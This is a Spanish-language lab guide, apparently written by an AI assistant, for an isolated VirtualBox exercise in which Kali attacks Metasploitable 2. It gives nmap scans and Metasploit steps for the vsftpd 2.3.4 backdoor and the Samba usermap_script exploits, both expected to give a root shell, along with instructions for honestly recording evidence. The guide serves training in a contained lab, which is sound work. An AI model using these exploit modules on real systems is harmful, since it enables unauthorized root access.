# Guía de ejecución manual y capturas

Esta guía sirve para continuar exclusivamente en el laboratorio aislado ya configurado. El asistente no ejecutó estos pasos ni declara sus resultados.

## 1. Antes de iniciar Kali

1. Kali ya está configurada con 2 GiB de RAM y ha recibido `192.168.56.103`. Si debe reiniciarla, cierre aplicaciones no necesarias en Windows y conserve margen de memoria para el host.
2. En VirtualBox, confirme que Kali solo tiene **Adaptador 1 = Adaptador solo-anfitrión / VirtualBox Host-Only Ethernet Adapter** y que los demás están deshabilitados. No habilite NAT ni adaptador puente.
3. Abra la consola de Kali e inicie sesión manualmente. Guarde `02_evidencias/01_entorno/03_virtualbox_dos_vms.png` mostrando ambas VMs encendidas y `04_kali_escritorio.png` cuando cargue el escritorio.
4. En una terminal de Kali ejecute y capture:

```bash
ip -4 addr
ip route
ping -c 4 192.168.56.102
```

Guarde la captura en `02_evidencias/02_conectividad/01_kali_ip_y_ruta.png` y el ping en `02_evidencias/02_conectividad/02_ping_kali_metasploitable.png`. Anote la IP real de Kali en `configuracion_red.md` y la bitácora.

5. En la consola de Metasploitable 2, identifique su IP y capturela en `02_evidencias/02_conectividad/03_metasploitable_ip.png`. La concesión DHCP observada por VirtualBox fue `192.168.56.102`; verifíquela en la VM antes de usarla.

## 2. Verificación de herramientas

En Kali ejecute, capture y registre las salidas reales:

```bash
msfdb status
msfconsole --version
nmap -sV -p 21,139,445 192.168.56.102
```

Si `msfdb status` muestra que no está inicializado, siga el procedimiento normal de Kali para inicializarlo; no lo reinicialice si ya está funcionando. Guarde las evidencias en `02_evidencias/01_entorno/05_msfdb_y_msfconsole.png` y `02_evidencias/03_practica_vsftpd/01_servicio_ftp.png`, además de una copia textual en `03_registros/comandos_ejecutados.txt`.

## 3. Práctica 1: VSFTPD 2.3.4 - solo ejecución manual

Con `192.168.56.102` confirmado como la IP de la VM objetivo aislada, abra `msfconsole` y siga la secuencia indicada por la guía académica:

```text
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
exploit
```

Capture antes de ejecutar (módulo y `RHOSTS`) en `02_evidencias/03_practica_vsftpd/02_configuracion_modulo.png`. Después, capture la salida real y una comprobación de identidad, por ejemplo `id`, en `03_resultado_e_id.png`.

Resultado esperado por la guía: una shell `uid=0(root)`. Si no aparece, guarde el error y marque el resultado como no obtenido. No modifique Metasploitable 2 para intentar corregir la vulnerabilidad.

## 4. Práctica 2: Samba 3.0.20 - solo ejecución manual

En una nueva consola de Metasploit y con la misma IP confirmada, siga la secuencia de la guía:

```text
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.102
exploit
```

Guarde la identificación de Samba en `02_evidencias/04_practica_samba/01_servicio_samba.png`, el módulo configurado en `02_configuracion_modulo.png` y la salida real junto con `id` en `03_resultado_e_id.png`.

Resultado esperado por la guía: una shell con acceso root. Si no ocurre, registre exactamente la salida de Metasploit en `03_registros/resultados_samba.txt` y no lo marque como exitoso.

## 5. Cierre

1. Actualice los tres registros de resultados, la bitácora y el índice de evidencias con fecha, comando, resultado y ruta de captura.
2. Apague las dos VMs desde sus sistemas invitados o desde la interfaz normal de VirtualBox al terminar.
3. Mantenga las capturas originales sin recortar ni reemplazar por imágenes simuladas.
